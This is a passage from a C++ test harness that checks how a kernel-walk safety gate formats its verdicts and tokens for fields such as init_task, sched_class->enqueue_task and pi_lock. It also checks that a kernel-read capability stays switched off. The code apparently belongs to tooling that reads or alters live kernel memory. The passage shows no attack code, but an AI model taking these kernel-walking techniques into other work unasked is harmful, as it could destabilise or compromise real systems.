            assert(std::strstr(line, "why=unknown-") != nullptr);
            char want[32];
            (void) snprintf(want, sizeof(want), "unknown-%016llx",
                            (unsigned long long) word);
            assert(std::strstr(line, want) != nullptr); /* word verbatim */
        }

        /* (U3b) word-selection helper, both branches: a store-miss finding
         * captured the stored VALUE (the garbage word itself - the trial-74
         * 0x5dd7376720 class); a load-miss finding records val=0 and stamps
         * its unclassifiable address instead. Grammar: the trial-74 garbage
         * formats as unknown-0000005dd7376720. */
        {
            Verdict sv{};
            sv.safe = false;
            sv.why = "unknown";
            sv.va = 0xffffff8012345000ULL;
            sv.val = 0x5dd7376720ULL; /* the carried fault word */
            assert(unknown_stamp_word(sv) == 0x5dd7376720ULL);
            char tok[32];
            (void) snprintf(tok, sizeof(tok), "unknown-%016llx",
                            (unsigned long long) unknown_stamp_word(sv));
            assert(std::strcmp(tok, "unknown-0000005dd7376720") == 0);
            Verdict lv{};
            lv.safe = false;
            lv.why = "unknown";
            lv.va = 0xffffff802a79bec0ULL; /* init_task page + 0x9EC-class */
            lv.val = 0;
            assert(unknown_stamp_word(lv) == lv.va);
        }

        /* (U4) named-why proceeds stay BIT-IDENTICAL at the stamp layer: the
         * glue prints verdict=SAFE + the bare why (no word suffix, no VETO
         * token) for a downgraded NAMED finding - the pass7.2 contract
         * re-pinned against the pass11 stamp change. */
        {
            Verdict v{};
            v.safe = false;
            v.field = "sched_class->enqueue_task";
            v.why = "image-indexed";
            v.phase = WalkPhase::WakeContinuation;
            assert(!predeposit_prio_veto(v, kPredepositTemplatePrio));
            assert(!predeposit_unknown_veto(v, kPredepositTemplatePrio));
            char line[192];
            const char *why_tok = v.why ? v.why : "-"; /* glue selection */
            (void) snprintf(line, sizeof(line),
                            "WALKGATE arm_id=%d verdict=%s field=%s why=%s "
                            "src=predeposit node_prio=%016llx lock_root=%016llx "
                            "lock_owner=%016llx",
                            0, "SAFE", v.field ? v.field : "-", why_tok,
                            (unsigned long long) kPredepositTemplatePrio,
                            (unsigned long long) kLock,
                            (unsigned long long) 0);
            std::printf("named-why stamp (U4): %s\n", line);
            assert(std::strstr(line, "verdict=SAFE") != nullptr);
            assert(std::strstr(line, "why=image-indexed") != nullptr);
            assert(std::strstr(line, "unknown-") == nullptr);
        }

        /* (U5) (B) dormancy math pin: a VALUE-INCAPABLE reader (presence-only:
         * rd can never return a word) under a FLIPPED flag marks every subject
         * unreadable => verified && !ok on EVERY arm => universal veto => the
         * permanent-stall class trials 70/71/72 prohibit. Executable evidence
         * for DIAGNOSIS23 §B: kTaskSideReaderAvailable MUST stay false until a
         * content-capable kernel-read lands (define + flip in one commit). */
        {
            const auto presence_only =
                    [](std::uintptr_t, std::size_t, std::uint64_t &out) {
                        out = 0;
                        return false; /* cannot return a value */
                    };
            const TaskSideVerdict v = task_side_gate(
                    kInitTask, 0, presence_only, kPage, kPage + 0x8000,
                    TaskSideOffsets{kTPiLock, kTPiWaiters, kTPiBlockedOn});
            assert(v.verified && !v.ok);
            assert(v.fail.unreadable);
            assert(v.fail.field != nullptr &&
                   std::strcmp(v.fail.field, "wake_pi_lock") == 0);
            assert(!kTaskSideReaderAvailable); /* dormancy is the correct state */
        }
    }

    std::printf("\nALL WALK-REPLAY CHECKS PASSED\n");
    return 0;
}
